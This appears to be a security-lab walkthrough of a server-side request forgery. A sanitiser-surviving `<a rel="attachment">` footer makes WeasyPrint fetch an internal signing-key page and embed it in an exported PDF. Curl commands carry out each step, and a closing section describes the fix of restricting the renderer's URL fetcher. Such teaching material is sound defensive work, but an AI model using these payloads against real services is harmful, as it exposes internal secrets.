# REST-VH-04 · The sanitiser kept `<a rel>`

## Goal

Get the config service's PDF signing key page (`http://config.nexalink.internal/pdf/signing-key`) into a PDF that
the API exports for you. The API's PDF footer, a workspace setting the web pages never show, goes through an HTML
sanitiser first.

## Steps

1. Open http://127.0.0.1:9080 and sign in as `maya.chen` (password `NexaLink!2026`). On **Settings → API keys**,
   create a key and keep it: the examples below use it as `$KEY`.
2. Read the API description, http://127.0.0.1:9080/api/v2/openapi.json. `POST /api/v2/collections/{id}/exports`
   says it prints the collection "with the workspace's PDF branding (the report title, the accent colour and the
   workspace's `branding.pdf.footer_html`)". `PATCH /api/v2/workspace` takes nested fields.
3. Find what the sanitiser removes. The answer of the PATCH shows the footer as stored:

   ```
   curl -s -X PATCH http://127.0.0.1:9080/api/v2/workspace -H "Authorization: Bearer $KEY" \
     -H 'Content-Type: application/json' -d '{"branding": {"pdf": {"footer_html":
     "<p>Larkspur</p><link rel=\"attachment\" href=\"http://config.nexalink.internal/pdf/signing-key\"><img src=\"http://config.nexalink.internal/\">"}}}'
   ```

   `<link>`, `<img>`, `<object>`, `<embed>`, `<style>` and every attribute with a CSS `url()` are gone. Links are not.
4. WeasyPrint embeds the target of `<a rel="attachment" href="…">` in the PDF as a file attachment, just as it does
   for `<link rel="attachment">`. Set that as the footer:

   ```
   curl -s -X PATCH http://127.0.0.1:9080/api/v2/workspace -H "Authorization: Bearer $KEY" \
     -H 'Content-Type: application/json' -d '{"branding": {"pdf": {"footer_html":
     "<p>Larkspur Logistics</p><a rel=\"attachment\" href=\"http://config.nexalink.internal/pdf/signing-key\">PDF signing policy</a>"}}}'
   ```

   The answer shows the anchor kept as it is.
5. Export a collection (`GET /api/v2/collections` lists them):

   ```
   curl -s -X POST http://127.0.0.1:9080/api/v2/collections/1/exports -H "Authorization: Bearer $KEY" \
     -H 'Content-Type: application/json' -d '{"format": "pdf"}'
   ```

   The answer lists `"attachments": [{"name": "signing-key", …}]`. Download the PDF from its `download_url` (with the
   same `Authorization` header) and open its attachments (in most PDF readers, the paper-clip panel). The attached
   page is the config service's **PDF signing key** page, and the academy marks the lab solved.
6. Reset the lab on the dashboard to put the workspace's footer back.

## Why it works

The sanitiser removes the ways HTML usually loads a resource, but WeasyPrint has one more: an anchor with
`rel="attachment"` is fetched while the PDF is written and embedded in it. The export service renders with
WeasyPrint's default URL fetcher, which fetches any address the markup names, internal ones included.

## In the patched build

The renderer fetches through `policy_url_fetcher`: whatever the markup asks for (stylesheet, image or attachment),
the address is resolved and must be a public one. `config.nexalink.internal` is refused, the export fails with
"We couldn't fetch that URL." and the academy records the attempt as *blocked*. A sanitiser is a second line at
best; the decision is made where the request is made.
